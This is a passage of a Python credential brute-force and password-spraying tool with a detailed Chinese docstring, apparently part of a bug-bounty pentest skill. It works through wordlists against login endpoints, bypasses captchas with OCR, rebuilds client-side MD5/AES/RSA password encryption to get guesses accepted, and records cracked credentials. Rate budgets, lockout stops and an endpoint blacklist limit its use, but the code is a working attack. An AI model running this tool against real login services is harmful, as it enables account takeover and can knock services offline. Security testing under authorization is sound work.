#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
login_bruteforce.py — 公益SRC模式登录爆破执行器（P1 级工具）。

规则口径全部硬编码在本文件，调用者只能收紧、不能放宽：

分支预算（硬编码）
  full   : userlist × passlist 全交叉；默认上限 300 次；组合数 >300 必须
           --confirm-full-branch，且始终受 --max-requests 硬上限（≤100000）。
  spray  : 每用户最多尝试 passlist 前 2 个密码（硬上限，不可调高）；
           锁定信号 → 停该用户；remain≤1 → 跳过该用户；命中 → 全局停。
  budget : 总尝试 ≤2 次（--max-requests 只能取更小）；命中即停。

预估闸门（硬编码，规则 P3-11）
  full 分支组合数 >300 或 --max-requests 高于默认 300 时，启动前按速率估算
  total_requests（完整组合空间 + 验证码拉取；预算截断不改变判定）→
  estimated_sec；预估 > 2 小时（7200s）→ 打印预估时长并拒绝启动（预估超
  2h 直接放弃，收益过低）；--confirm-time 显式放行。
  --dry-run / --probe-captcha 0 请求路径不触发。

停止条件优先级（硬编码）
  命中(success) > 锁定(full/budget=全局熔断；spray=停该用户)
  > 429/403(全局熔断 + hostctl register banned) > --max-requests > --max-seconds
  > 字典耗尽。

时间闸（--max-seconds，默认 7200s）
  本轮运行超过该秒数 → 停止发新请求，已完成部分按现有格式落盘
  （attempts.jsonl / state.json / SUCCESS.json），打印「时间闸触发」摘要，
  正常退出（exit 0，SUMMARY.stopped_reason=time_budget）。

验证码（预算隔离：OCR 拉取/识别单独计数，绝不挤占登录尝试预算）
  --probe-captcha      : 独立探测模式，拉 --probe-count(硬上限10) 张逐张 OCR，
                         输出 captcha_verdict.json 后退出；不发登录请求、不计预算。
  --ocr-mode reuse     : 开头拉一张 OCR 一次，全程复用同一 code。
  --ocr-mode ocr       : 每次尝试前现拉现识别；OCR 3 次仍失败 → 该组合记
                         captcha_failed 并跳过（不发包、不占登录预算），
                         连续 5 次 → 熔断。
  --captcha-method POST: 验证码走 POST 拉取（默认 GET，原行为不变）；请求体用
                         --captcha-body（支持 {ts}/{ts_ms}/{nonce} 占位符）；响应
                         为 JSON 时用 --captcha-img-jsonpath 点分路径取图片字段
                         （如 data.img），base64 字符串（可带 data:image/...;base64,
                         前缀）自动解码为图片字节供 OCR；提取失败返回 None →
                         走现有重试/熔断逻辑。

命中判定
  默认：status ∈ --success-status 且（--success-regex 命中；未提供则 status 即命中）。
  --success-jsonpath "path==value"：status ∈ --success-status 且（--success-regex 或
    --success-jsonpath 任一命中；两者都未提供时按原逻辑）。点分路径，无 == 时字段
    存在即命中；响应非 JSON 或路径缺失 → 该判定未命中，不报错。
  --fail-jsonpath：与 --fail-regex 同优先级，命中即把 hit 置 False。

动态字段与预请求（每次尝试自动替换，URL 与模板均支持）
  {ts}    当前 unix 秒；{ts_ms} 当前毫秒；{nonce} 随机 16 位小写 hex。
  {token} 预请求提取的 token（未启用预请求时替换为空串）。
  密码变换：{pwd_b64}（base64）、{pwd_urlenc}（URL 编码，保留 / 不编码的默认行为）；
    --pwd-transform none|b64|urlenc 作用于 {pwd} 本身（默认 none=原文）。
  预请求：--pre-request-url + --token-jsonpath（或 --token-regex 含捕获组）二选一
    从预请求响应提取 token 供 {token} 使用；默认开头执行一次全程复用，
    --refresh-token 改为每次登录尝试前重新执行。预请求单独计数 pre_requests
    （SUMMARY 输出），不计入登录请求预算。
  注：原「占位符集无法生成哈希链」的限制（本节原描述与 _pwd_values()）已由下方增量扩展的
  --chain 摘要链取代；未使用 --chain 时上述行为一字不变。

增量扩展（2026-09-14；未使用下列任一参数时，行为与扩展前完全一致）
  自定义摘要链
    --chain <DSL> / --chain-file <path>：把 (user, pass, captcha, 预取动态值) 映射成请求
      字段值，结果以 {chain}（--chain-name 可改名）插入 URL 与请求体模板。
    --chain-name <NAME>：链结果占位符名（默认 chain）；模板/URL 中出现该占位符即视为满足
      「必须含 {user} 或 {pwd}」的模板校验。
  链 DSL 语法（任意嵌套；函数名大小写敏感）
    md5(x) sha256(x)          → UTF-8 字节摘要的小写十六进制串
    base64(x)                 → 标准 base64 文本（x 为 str 时先按 UTF-8 编码）
    hex(x)                    → UTF-8 字节的小写十六进制串
    upper(x)                  → 大写（str 走 str.upper()，bytes 走 bytes.upper()）
    concat(a,b,...)           → 拼接；任一段为二进制时结果为二进制（文本段按 UTF-8 编码）
    aes-ecb-pkcs7(key,data)   → AES-ECB + PKCS7 加密后的原始密文字节（key 必须为 16/24/32
                                字节，UTF-8 计长，否则报错）
    rsa-pkcs1v15(keyRef,data) → RSA PKCS#1 v1.5 加密后的原始密文字节（JSEncrypt 口径：最终
                                按 base64 文本插入）；keyRef 为 --rsa-key 注册的 NAME（裸
                                标识符或 'NAME' 字面量，见下方「RSA 算子扩展」段）
    字面量：'...' 或 "..."（反斜杠转义）；占位符：{user} {pass} {captcha} {ts} {ts_ms}
      {nonce} + --pre-regex 命名的 {NAME}（如 {chCode}）。{pass} = 原样口令（链专用；
      --pwd-transform 只作用于请求模板里的 {pwd}，链内不受其影响）。
    链最终值为二进制时，插入请求前按 base64 文本处理（启动时打印 [warn] 提示）。
    两条真实链（文档示例/自测向量，代码内不特化任何目标）：
      ztb: md5(concat(md5(concat({user},':PB:',{pass})),':',{captcha},':'))
           ⇔ md5(md5(uid:PB:pwd)+":"+captcha+":")
      xb : base64(aes-ecb-pkcs7({chCode}, sha256({pass})))
           其中 {chCode} 由 --pre + --pre-regex 每请求抓取
  动态值预取（每次尝试前执行，与登录请求同一 httpx 会话 cookie）
    --pre <url>（可多次）+ --pre-regex <NAME:PATTERN>（可多次）：逐 URL GET，再对响应文本
      逐个正则取值存入 {NAME}（含捕获组取第 1 组，否则取整段匹配）；未命中的名字置空串。
      单独计数 pre_requests（与 --pre-request-url 同一计数器），不计入登录请求预算。
  验证码文本化
    --captcha-regex <PATTERN>：验证码响应为文本（非图片）时按正则取值作 {captcha}（含捕获
      组取第 1 组）；失败按 OCR 失败口径处理（跳过该组合、不计登录预算、计入 captcha_failed）。
    --captcha-ocr：显式启用 OCR 路径（等价于把 --ocr-mode 置为 ocr；已给 --ocr-mode 时以
      显式值为准）。与 --captcha-regex 同时给出时「先正则、失败再 OCR」。
  判别性登录判定
    --judge diff  ：自动基线。先发 N 次（--judge-baseline-n，默认 3，硬上限 10）故意错密码的
                    控制请求，采集指纹 status+body_len+body_sha1_8+Location+Set-Cookie 摘要；
                    控制组指纹必须彼此完全一致，否则 JUDGE-UNDETERMINED（exit 3）。随后每次
                    尝试与基线逐项比对：全同 ⇒ 失败，有差异 ⇒ 命中。
    --judge probe ：二次判据。--judge-probe <url> + --judge-probe-match <regex>，每次尝试后
                    GET 该页，命中正则 ⇒ 命中；否则失败。登录前先做基线探针（必须 200、结果
                    一致且不命中，否则 JUDGE-UNDETERMINED）。
    --judge none  ：只记录，永不宣称命中（hit 恒为 False；用于纯取证/校准）。
    未给 --judge ⇒ 原判定逻辑（--success-regex/--success-jsonpath/--success-status）。
    基线不可判别（控制组互不一致 / 基线探针不可达 / probe 基线已命中 / 全程无一次指纹差异）
    ⇒ 打印 JUDGE-UNDETERMINED 并以 exit 3 结束，绝不宣称命中。
    基线控制请求是真实登录 POST：计入 --max-requests 预算、按 --rate 限速、逐条落
    attempts.jsonl（带 judge_baseline 标记）；judge 探针请求单独计数 judge_probes。
    --judge-baseline-user <name>：基线控制请求所用用户名（默认取 userlist 首个用户）。
  现有停止条件在判定模式下原样保留（首中即停、锁定/429/403 熔断、预算上限、时间闸）。
  离线自检
    --dry-run 在上述参数启用时额外打印：链 DSL、样例 (user,pass[,captcha/…]) 的链计算结果、
    完整请求计划（方法/URL/参数），且不发送任何请求；样例由 --dry-run-sample "k=v,k2=v2"
    给定（默认 user=admin,pass=123456,captcha=0000），对应 SUMMARY.chain / SUMMARY.judge。

RSA 算子扩展（2026-09-14 第二期；未使用 --rsa-key/rsa-pkcs1v15 时行为与上一期完全一致）
  --rsa-key NAME=PATH（可多次）：注册公钥供链算子引用，**只需公钥，不需要私钥**。
    PATH 支持 JSEncrypt 常见的两种形态：①PEM（-----BEGIN PUBLIC KEY-----，X.509
    SubjectPublicKeyInfo）；②只有 base64 裸串（如 MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQC…，
    自动补齐 PEM 头尾；允许被空白/换行切分，也接受 URL-safe 字符 _ -）。公钥指数由公钥
    本身决定（JSEncrypt 默认 65537）。
    文件不存在 / 内容为空 / 非法 PEM / base64 解码失败 / 非 RSA 公钥 ⇒ 启动期 exit 2，
    不发任何请求。
  链算子 rsa-pkcs1v15(keyRef, data)：对 data 的 UTF-8 字节做 PKCS#1 v1.5 加密，返回**原始
    密文字节**；链最终值为 bytes ⇒ 按 base64 文本插入 URL/模板，即 JSEncrypt 送出的形态。
    keyRef 写法：裸标识符 NAME 或字符串字面量 'NAME'（须已在 --rsa-key 注册，否则启动期
    exit 2；其他位置的裸标识符在求值期报错）。明文长度必须 ≤ 模长-11 字节，否则 ChainError
    且不发包。可与 concat()/hex()/upper() 组合；**不要再套 base64()**（算子输出已是密文字节，
    外层 base64() 会二次编码）。
    非确定性：PKCS#1 v1.5 带随机填充，同一明文每次密文不同 —— 这是预期行为，不是失败；
    --dry-run 只展示一次样例密文。
    与 --chain/--chain-file、--chain-name、--pre/--pre-regex、--captcha-ocr、--judge 正交；
    --dry-run 时打印链 DSL、样例密文（base64）、rsa_keys/rsa_refs 与完整请求计划，
    requests_sent=0。
  仍不支持（如实交底）：RSA-OAEP / PKCS#1 v2 系列；私钥运算（解密、签名、私钥解密验证）；
    加密私钥 PEM（passphrase 保护）与 PKCS#8 私钥；证书文件（.crt/.cer/.der，请先自行导出
    公钥 PEM）；--rsa-exponent 显式覆盖指数（指数只能随公钥文件给出）；非 RSA 公钥算法
    （EC/Ed25519 直接拒绝）；多密钥轮换/按用户选密钥（同一次运行 NAME→公钥固定）。

黑名单（硬编码）
  URL 含 ComHandler.ashx 且含 act=UserLogin（ZLSoft QWPlatform）→ exit 2 拒绝启动：
  历史实测约 28 次登录请求即耗尽 IIS 应用池（DoS），禁止任何爆破，
  弱口令验证需目标方提供有效口令。
  --forbidden-host-file 每行一个 host:port 或 URL 子串，作为额外黑名单。

证据与状态
  <save-dir>/attempts.jsonl  每次尝试一行 JSON（密码明文，内部取证文件）
  <save-dir>/resp_<seq>.txt  命中/锁定/429/403/连接异常的原始响应另存
  <save-dir>/SUCCESS.json    命中即写（user/pwd/attempt_seq/raw 路径）后停止
  --state-file               默认 <save-dir>/state.json 常开：记录已尝试 (user,pwd)、
                             locked_users、remain_skipped_users、计数器；重跑自动跳过
                             已尝试组合（断点续跑，原子写 tmp→rename）。
  stdout 摘要中密码一律脱敏（前2后2）；明文只落 attempts.jsonl / SUCCESS.json。
  {pwd_b64}/{pwd_urlenc} 及 --pwd-transform 变换后的值同样脱敏。

依赖：httpx（代理语义与同目录 http_test.py 完全一致），Python 3.8 纯语法。

用法示例（pwsh 先 $env:PYTHONIOENCODING='utf-8'）：
  python login_bruteforce.py --url http://target/login --branch spray ^
    --data-template "user={user}&pwd={pwd}&code={captcha}" ^
    --userlist users.txt --passlist top3000.txt ^
    --captcha-url http://target/captcha.jpg --captcha-field code --ocr-mode ocr ^
    --success-regex "\"ok\":1" --rate 3 ^
    --save-dir <WORKSPACE_DIR>\\evidence\\bruteforce

  # --data-file：模板从文件读原始内容（根治 PowerShell 5.1 剥内嵌双引号），与 --data-template 互斥
  python login_bruteforce.py --url http://target/api/login --branch budget ^
    --data-file body.json ^
    --pwd-transform urlenc --success-jsonpath "code==0" ^
    --pre-request-url http://target/api/nonce --token-jsonpath data.token --refresh-token ^
    --headers-file extra_headers.json ^
    --save-dir <WORKSPACE_DIR>\\evidence\\bruteforce

exit 码：0=正常完成（无论是否命中）；1=熔断/异常；2=黑名单拒绝/预估闸门拒绝/参数错误；
         3=JUDGE-UNDETERMINED（判定模式基线不可判别，绝不宣称命中）。
"""

import argparse
import base64
import hashlib
import inspect
import json
import os
import re
import subprocess
import sys
import time
import urllib.parse

import httpx

from http_test import (
    build_proxy_url,
    mask_url_credentials,
    parse_headers,
    prepare_body,
    proxy_host_port,
    resolve_effective_proxy_from_config,
)

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.abspath(os.path.join(SCRIPT_DIR, "..", "..", "..", ".."))
# 默认字典按仓库相对路径解析（不硬编码机器绝对路径），可被 CLI 覆盖
DEFAULT_USERLIST = os.path.join(REPO_ROOT, "workspace", "tools", "zidian", "中文姓名(简写、全拼).txt")
DEFAULT_PASSLIST = os.path.join(REPO_ROOT, "workspace", "tools", "zidian", "top3000.txt")
DEFAULT_HOSTCTL = os.path.join(REPO_ROOT, "workspace", "tools", "hostctl.py")
DEFAULT_OCR_TOOL = os.path.join(REPO_ROOT, "workspace", "tools", "run_ddddocr.py")
DEFAULT_SAVE_DIR = os.path.join(REPO_ROOT, "workspace", "evidence", "bruteforce")

# ---- 出口自证（1.50.0 起）----
# 规范与自洽矩阵的来源：workspace\tools\verify_egress.py:63-85（TIERS/MODES/SRC_VALUES/
# REQUIRED_KEYS/TIER_MODE_MATRIX）。此处内联一份常量：verify_egress.py **不在本脚本的双落点集内**
# （.agents\skills\vibe-pentest\scripts\ 下无该件），跨目录 import 不可靠。
# 漂移由自测守住：对两份常量做逐字比对。
EGRESS_TIERS = ("B1", "B2", "B3", "B4", "B5")
EGRESS_SRC_VALUES = ("default", "cli", "env")
EGRESS_TIER_MODE = {"B1": "direct", "B2": "pool", "B3": "pool", "B4": "vps"}

# ============ 硬编码护栏常量（P1：任何 CLI 参数都不能放宽以下口径） ============
FULL_BRANCH_GATE = 300        # full 分支组合数超过该值必须 --confirm-full-branch
TWO_HOUR_GATE_SEC = 7200      # 规则 P3-11：预估总时长超过该秒数直接放弃（--confirm-time 显式放行）
MAX_REQUESTS_CEILING = 100000  # --max-requests 绝对硬上限
SPRAY_PW_PER_USER = 2          # spray 每用户密码数硬上限（取 passlist 前 2 个）
BUDGET_TOTAL = 2               # budget 分支总尝试硬上限
PROBE_COUNT_CAP = 10           # 验证码探测次数硬上限
OCR_TRIES_PER_ATTEMPT = 3      # 单个登录组合的验证码拉取+OCR 重试上限
OCR_CONSECUTIVE_BREAK = 5      # 连续 captcha_failed 熔断阈值
CONN_ERROR_BREAK = 5           # 连续连接异常熔断阈值
REMAIN_SKIP_THRESHOLD = 1      # remain <= 该值 → 停止尝试该用户（spray）
BANNED_STATUS = frozenset((429, 403))  # 全局熔断状态码
STATE_PAIR_SEP = "\x1f"
DEFAULT_RATE = 3.0
DEFAULT_TIMEOUT = 120.0
DEFAULT_MAX_REQUESTS = 300
DEFAULT_LOCK_PATTERN = "锁定|locked"
DEFAULT_REMAIN_PATTERN = r"还有(\d+)次"
DEFAULT_MAX_SECONDS = 7200.0    # 时间闸默认 2 小时：运行超时停止发新请求并落盘退出（exit 0）
JUDGE_BASELINE_N_CAP = 10       # --judge-baseline-n 硬上限（基线控制请求数）
JUDGE_PROBE_ERR_BREAK = 3       # probe 判据连续探测失败阈值 → JUDGE-UNDETERMINED
CHAIN_NAME_RE = r"^[A-Za-z_][A-Za-z0-9_]*$"
DEFAULT_CHAIN_NAME = "chain"
DEFAULT_RSA_EXPONENT = 65537   # JSEncrypt 默认公钥指数（仅文档口径；实际指数随公钥文件给出）
DEFAULT_DRY_SAMPLE = "user=admin,pass=123456,captcha=0000"
DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

EXIT_OK = 0      # 正常完成（hit / exhausted / budget_exhausted / time_budget / dry-run / probe）
EXIT_BREAK = 1   # 熔断/异常（locked 全局 / banned / conn_error / captcha_broken / interrupted）
EXIT_REJECT = 2  # 黑名单拒绝 / 参数错误
EXIT_UNDETERMINED = 3  # 判定模式基线不可判别（JUDGE-UNDETERMINED，绝不宣称命中）

BRANCHES = ("full", "spray", "budget")
OCR_MODES = ("none", "reuse", "ocr")
JUDGE_MODES = ("diff", "probe", "none")


def out(msg):
    print(msg, flush=True)


def fail(msg, code=EXIT_REJECT):
    print("[!] " + msg, file=sys.stderr, flush=True)
    sys.exit(code)


def mask_secret(value):
    """stdout 脱敏：前2后2，过短全掩码。明文只允许落 attempts.jsonl / SUCCESS.json。"""
    value = value or ""
    if len(value) <= 4:
        return "****"
    return value[:2] + "****" + value[-2:]


def load_wordlist(path):
    if not path or not os.path.isfile(path):
        fail("字典文件不存在: %s" % path)
    items = []
    with open(path, "rb") as fh:
        raw = fh.read()
    text = None
    for enc in ("utf-8-sig", "gb18030"):
        try:
            text = raw.decode(enc)
            break
        except (UnicodeDecodeError, LookupError):
            continue
    if text is None:
        fail("字典文件无法解码（尝试 utf-8/gb18030 均失败）: %s" % path)
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        items.append(line)
    if not items:
        fail("字典文件为空: %s" % path)
    return items


def parse_cookie_str(raw):
    cookies = {}
    for part in (raw or "").split(";"):
        if "=" not in part:
            continue
        name, value = part.split("=", 1)
        name = name.strip()
        if name:
            cookies[name] = value.strip()
    return cookies


def compile_or_fail(pattern, name, flags=0):
    if not pattern:
        return None
    try:
        return re.compile(pattern, flags)
    except re.error as exc:
        fail("%s 正则无效: %s (%s)" % (name, pattern, exc))


def parse_status_list(raw):
    values = set()
    for piece in re.split(r"[,\s]+", (raw or "").strip()):
        if not piece:
            continue
        try:
            values.add(int(piece))
        except ValueError:
            fail("--success-status 需为数字或逗号分隔数字，得到: %r" % raw)
    if not values:
        fail("--success-status 解析结果为空")
    return values


_MISSING = object()


def dotted_get(obj, path):
    """按点分路径取 JSON 值：支持 dict 键与 list 整数下标；路径缺失返回 _MISSING。"""
    cur = obj
    for part in path.split("."):
        if isinstance(cur, dict) and part in cur:
            cur = cur[part]
        elif isinstance(cur, list) and part.isdigit() and int(part) < len(cur):
            cur = cur[int(part)]
        else:
            return _MISSING
    return cur


def decode_captcha_image_field(value):
    """验证码图片字段解码：base64 字符串（可带 data:image/...;base64, 前缀）→ bytes。

    非字符串/解码失败返回 None（走现有重试/熔断逻辑）。
    """
    if value is None or value is _MISSING or not isinstance(value, str):
        return None
    text = value.strip()
    if "," in text:
        head, _, rest = text.partition(",")
        if "base64" in head:
            text = rest
    try:
        return base64.b64decode(text)
    except (ValueError, TypeError):
        return None


def load_template_file(path):
    """--data-file：读原始内容作为请求体模板（utf-8-sig 优先，gb18030 兜底）。"""
    if not path or not os.path.isfile(path):
        fail("--data-file 文件不存在: %s" % path)
    with open(path, "rb") as fh:
        raw = fh.read()
    text = None
    for enc in ("utf-8-sig", "gb18030"):
        try:
            text = raw.decode(enc)
            break
        except (UnicodeDecodeError, LookupError):
            continue
    if text is None:
        fail("--data-file 无法解码（尝试 utf-8/gb18030 均失败）: %s" % path)
    return text.rstrip("\r\n")


def load_headers_file(path):
    """--headers-file：JSON 对象 {"K":"V",...} → (key, value) 列表（保持文件内顺序）。"""
    if not os.path.isfile(path):
        fail("--headers-file 文件不存在: %s" % path)
    try:
        with open(path, "r", encoding="utf-8-sig") as fh:
            data = json.load(fh)
    except (OSError, ValueError) as exc:
        fail("--headers-file 解析失败: %s (%s)" % (path, exc))
    if not isinstance(data, dict):
        fail("--headers-file 需为 JSON 对象 {\"K\":\"V\",...}: %s" % path)
    pairs = []
    for key, value in data.items():
        pairs.append((str(key).strip(), str(value).strip()))
    return pairs


def parse_jsonpath_option(raw, name):
    """解析 "path==value"：点分路径；无 == 时 value=None（字段存在即命中）。"""
    raw = (raw or "").strip()
    if not raw:
        return None
    if "==" in raw:
        path, _, expected = raw.partition("==")
    else:
        path, expected = raw, None
    path = path.strip()
    if not path:
        fail("%s 点分路径为空: %r" % (name, raw))
    return path, expected


def check_url_safety(url, forbidden_host_file):
    """ZLSoft QWPlatform 硬黑名单 + --forbidden-host-file 附加黑名单。"""
    low = (url or "").lower()
    if "comhandler.ashx" in low and "act=userlogin" in low:
        out("==============================================================")
        out("[黑名单] ZLSoft QWPlatform 登录接口（ComHandler.ashx + act=UserLogin）")
        out("  历史实测（某目标两次复现）：约 28 次登录请求即耗尽")
        out("  IIS 应用池，服务器整体无响应 25 分钟以上 —— 属破坏性/DoS 行为。")
        out("  本工具禁止对该接口爆破；弱口令验证需目标方提供有效口令后单次验证。")
        out("==============================================================")
        sys.exit(EXIT_REJECT)
    if forbidden_host_file:
        if not os.path.isfile(forbidden_host_file):
            fail("--forbidden-host-file 文件不存在: %s" % forbidden_host_file)
        with open(forbidden_host_file, "r", encoding="utf-8-sig", errors="replace") as fh:
            for line in fh:
                token = line.strip()
                if not token or token.startswith("#"):
                    continue
                if token.lower() in low:
                    out("[黑名单] URL 命中 --forbidden-host-file 条目 %r → 拒绝启动" % token)
                    sys.exit(EXIT_REJECT)


def reconfigure_stdio():
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            try:
                stream.reconfigure(errors="replace")
            except Exception:
                pass  # 个别环境不支持 reconfigure，保持原样即可


class ChainError(ValueError):
    """--chain DSL 的解析/求值错误（启动期 fail / dry-run 直接报错，绝不静默降级）。"""


def _chain_as_bytes(value):
    if isinstance(value, bytes):
        return value
    return str(value).encode("utf-8")


def _chain_md5(value):
    return hashlib.md5(_chain_as_bytes(value)).hexdigest()


def _chain_sha256(value):
    return hashlib.sha256(_chain_as_bytes(value)).hexdigest()


def _chain_b64(value):
    return base64.b64encode(_chain_as_bytes(value)).decode("ascii")


def _chain_hex(value):
    return _chain_as_bytes(value).hex()


def _chain_upper(value):
    return value.upper() if isinstance(value, bytes) else str(value).upper()


def _chain_concat(*values):
    """拼接：任一段为 bytes → 结果为 bytes（文本段按 UTF-8 编码）；否则 str 拼接。"""
    if any(isinstance(value, bytes) for value in values):
        return b"".join(_chain_as_bytes(value) for value in values)
    return "".join(str(value) for value in values)


def _aes_ecb_pkcs7_encrypt(key_bytes, data_bytes):
    """AES-ECB + PKCS7 加密，返回**原始密文字节**。

    懒加载第三方库（与 --chain 无关的既有功能不受影响）：优先 pycryptodome
    （Crypto.Cipher.AES），缺失则回退 cryptography 的 Cipher(algorithms.AES, modes.ECB)；
    两者都缺失时明确报错。key 必须为 16/24/32 字节。
    """
    if len(key_bytes) not in (16, 24, 32):
        raise ChainError("aes-ecb-pkcs7 的 key 必须为 16/24/32 字节（UTF-8 计长），得到 %d 字节"
                         % len(key_bytes))
    pad = 16 - (len(data_bytes) % 16)
    padded = data_bytes + bytes([pad]) * pad
    try:
        from Crypto.Cipher import AES as _pycrypto_aes
        return _pycrypto_aes.new(key_bytes, _pycrypto_aes.MODE_ECB).encrypt(padded)
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    except ImportError:
        raise ChainError("aes-ecb-pkcs7 需要 pycryptodome 或 cryptography（两者均不可用）")
    encryptor = Cipher(algorithms.AES(key_bytes), modes.ECB()).encryptor()
    return encryptor.update(padded) + encryptor.finalize()


# ============ 增量扩展（第二期）：RSA PKCS#1 v1.5 公钥加密算子 ============

def _rsa_pem_bytes_from_text(text):
    """公钥文本 → PEM 字节：已是 PEM 原样返回；否则按 base64 裸串补齐 PEM 头尾。

    JSEncrypt 页面上的公钥常以 base64 裸串给出（无 -----BEGIN 头），本函数自动补头尾；
    裸串允许被空白/换行切分，URL-safe 字符 _ - 归一化为标准字母表。
    """
    raw = (text or "").strip()
    if not raw:
        raise ChainError("公钥文件内容为空")
    if "-----BEGIN" in raw:
        return raw.encode("utf-8")
    compact = re.sub(r"\s+", "", raw).replace("-", "+").replace("_", "/").rstrip("=")
    if not compact:
        raise ChainError("公钥文件既非 PEM 也无 base64 内容")
    try:
        base64.b64decode(compact + "=" * (-len(compact) % 4), validate=True)
    except Exception:
        raise ChainError("公钥 base64 裸串解码失败（既非 PEM 也非合法 base64 文本）")
    body = "\n".join(compact[idx:idx + 64] for idx in range(0, len(compact), 64))
    return ("-----BEGIN PUBLIC KEY-----\n" + body + "\n-----END PUBLIC KEY-----\n").encode("ascii")


def _load_rsa_public_key_from_file(path):
    """读取 --rsa-key 指定的公钥文件 → RSA 公钥对象（懒加载 cryptography）。

    失败一律抛 ChainError（调用方在 main() 启动期转 exit 2，绝不带病发包）。
    """
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import rsa as _rsa_algo
    except ImportError:
        raise ChainError("rsa-pkcs1v15 需要 cryptography 库（本机未安装）")
    if not os.path.isfile(path):
        raise ChainError("公钥文件不存在: %s" % path)
    with open(path, "rb") as fh:
        raw = fh.read()
    text = None
    for enc in ("utf-8-sig", "ascii", "gb18030"):
        try:
            text = raw.decode(enc)
            break
        except (UnicodeDecodeError, LookupError):
            continue
    if text is None:
        raise ChainError("公钥文件无法解码为文本（尝试 utf-8/ascii/gb18030 均失败）: %s" % path)
    pem = _rsa_pem_bytes_from_text(text)
    try:
        pub = serialization.load_pem_public_key(pem)
    except Exception as exc:
        raise ChainError("非法公钥（PEM/base64 无法解析，%s）: %s" % (type(exc).__name__, exc))
    if not isinstance(pub, _rsa_algo.RSAPublicKey):
        raise ChainError("公钥不是 RSA 公钥（得到 %s）；rsa-pkcs1v15 仅支持 RSA"
                         % type(pub).__name__)
    return pub


def load_rsa_keys(specs):
    """--rsa-key NAME=PATH（可多次）→ ({NAME: 公钥对象}, [(NAME, 绝对路径)])。

    任一规格语法错误/名字非法/重复/加载失败 → 抛 ChainError（启动期 exit 2，不发包）。
    """
    keys = {}
    listed = []
    for item in specs or []:
        name, sep, path = (item or "").partition("=")
        name = name.strip()
        path = path.strip()
        if not sep or not name or not path:
            raise ChainError("--rsa-key 需为 NAME=PATH 形式，得到: %r" % item)
        if not CHAIN_PLACEHOLDER_RE.match(name):
            raise ChainError("--rsa-key 名字非法（需 [A-Za-z_][A-Za-z0-9_]*）: %r" % name)
        if name in keys:
            raise ChainError("--rsa-key 名字重复注册: %s" % name)
        keys[name] = _load_rsa_public_key_from_file(path)
        listed.append((name, os.path.abspath(path)))
    return keys, listed


def _rsa_pkcs1v15_encrypt(pub, data_bytes):
    """RSA PKCS#1 v1.5 加密 → 原始密文字节（随机填充：同一明文每次密文不同，属预期）。"""
    try:
        from cryptography.hazmat.primitives.asymmetric import padding
    except ImportError:
        raise ChainError("rsa-pkcs1v15 需要 cryptography 库（本机未安装）")
    key_len = (pub.key_size + 7) // 8
    if len(data_bytes) > key_len - 11:
        raise ChainError("rsa-pkcs1v15 明文过长（%d 字节 > 模长 %d 字节 - 11）：JSEncrypt 侧同样"
                         "无法加密该明文" % (len(data_bytes), key_len))
    return pub.encrypt(data_bytes, padding.PKCS1v15())


def _resolve_rsa_key(ref_node, keys):
    """解析 rsa-pkcs1v15 的第一个参数（裸标识符或字符串字面量）→ 公钥对象。"""
    if ref_node[0] == "ident":
        name = ref_node[1]
    elif ref_node[0] == "lit":
        name = ref_node[1].strip()
    else:
        raise ChainError("rsa-pkcs1v15 的第一个参数必须是密钥名（裸标识符 NAME 或 'NAME'），"
                         "不能是占位符或函数调用")
    if not keys or name not in keys:
        raise ChainError("rsa-pkcs1v15 密钥名 %r 未注册；用 --rsa-key %s=PATH 提供公钥%s"
                         % (name, name,
                            ("（已注册: %s）" % ", ".join(sorted(keys))) if keys else ""))
    return keys[name]


def chain_keyrefs(node, acc=None):
    """收集链 AST 中 rsa-pkcs1v15 引用的密钥名（用法非法时抛 ChainError，启动期校验用）。"""
    if acc is None:
        acc = set()
    if node[0] == "call":
        _kind, fname, args = node
        if fname == "rsa-pkcs1v15":
            if not args:
                raise ChainError("rsa-pkcs1v15(keyRef,data) 缺少参数")
            ref = args[0]
            if ref[0] == "ident":
                acc.add(ref[1])
            elif ref[0] == "lit":
                name = ref[1].strip()
                if not CHAIN_PLACEHOLDER_RE.match(name):
                    raise ChainError("rsa-pkcs1v15 的密钥名非法（需 [A-Za-z_][A-Za-z0-9_]*）: %r"
                                     % ref[1])
                acc.add(name)
            else:
                raise ChainError("rsa-pkcs1v15 的第一个参数必须是密钥名（裸标识符 NAME 或 'NAME'）")
        for arg in args:
            chain_keyrefs(arg, acc)
    return acc


# 函数表：名称 → (最少参数, 最多参数或 None=不限, 实现)
CHAIN_FUNCS = {
    "md5": (1, 1, _chain_md5),
    "sha256": (1, 1, _chain_sha256),
    "base64": (1, 1, _chain_b64),
    "hex": (1, 1, _chain_hex),
    "upper": (1, 1, _chain_upper),
    "concat": (1, None, _chain_concat),
    "aes-ecb-pkcs7": (2, 2, None),
    "rsa-pkcs1v15": (2, 2, None),
}

CHAIN_PLACEHOLDER_RE = re.compile(CHAIN_NAME_RE)


class _ChainParser(object):
    """--chain DSL 递归下降解析器：f(x)、字面量、占位符、任意嵌套。"""

    def __init__(self, text):
        self.text = text or ""
        self.pos = 0

    def parse(self):
        node = self._expr()
        self._skip_ws()
        if self.pos != len(self.text):
            raise ChainError("链尾存在多余内容: %r" % self.text[self.pos:])
        return node

    def _skip_ws(self):
        while self.pos < len(self.text) and self.text[self.pos] in " \t\r\n":
            self.pos += 1

    def _string(self):
        quote = self.text[self.pos]
        self.pos += 1
        buf = []
        while self.pos < len(self.text):
            ch = self.text[self.pos]
            if ch == "\\":
                if self.pos + 1 >= len(self.text):
                    raise ChainError("字符串字面量以反斜杠结尾")
                nxt = self.text[self.pos + 1]
                buf.append({"n": "\n", "t": "\t", "r": "\r"}.get(nxt, nxt))
                self.pos += 2
                continue
            if ch == quote:
                self.pos += 1
                return "".join(buf)
            buf.append(ch)
            self.pos += 1
        raise ChainError("字符串字面量缺少结束引号 %s" % quote)

    def _expr(self):
        self._skip_ws()
        if self.pos >= len(self.text):
            raise ChainError("表达式意外结束")
        ch = self.text[self.pos]
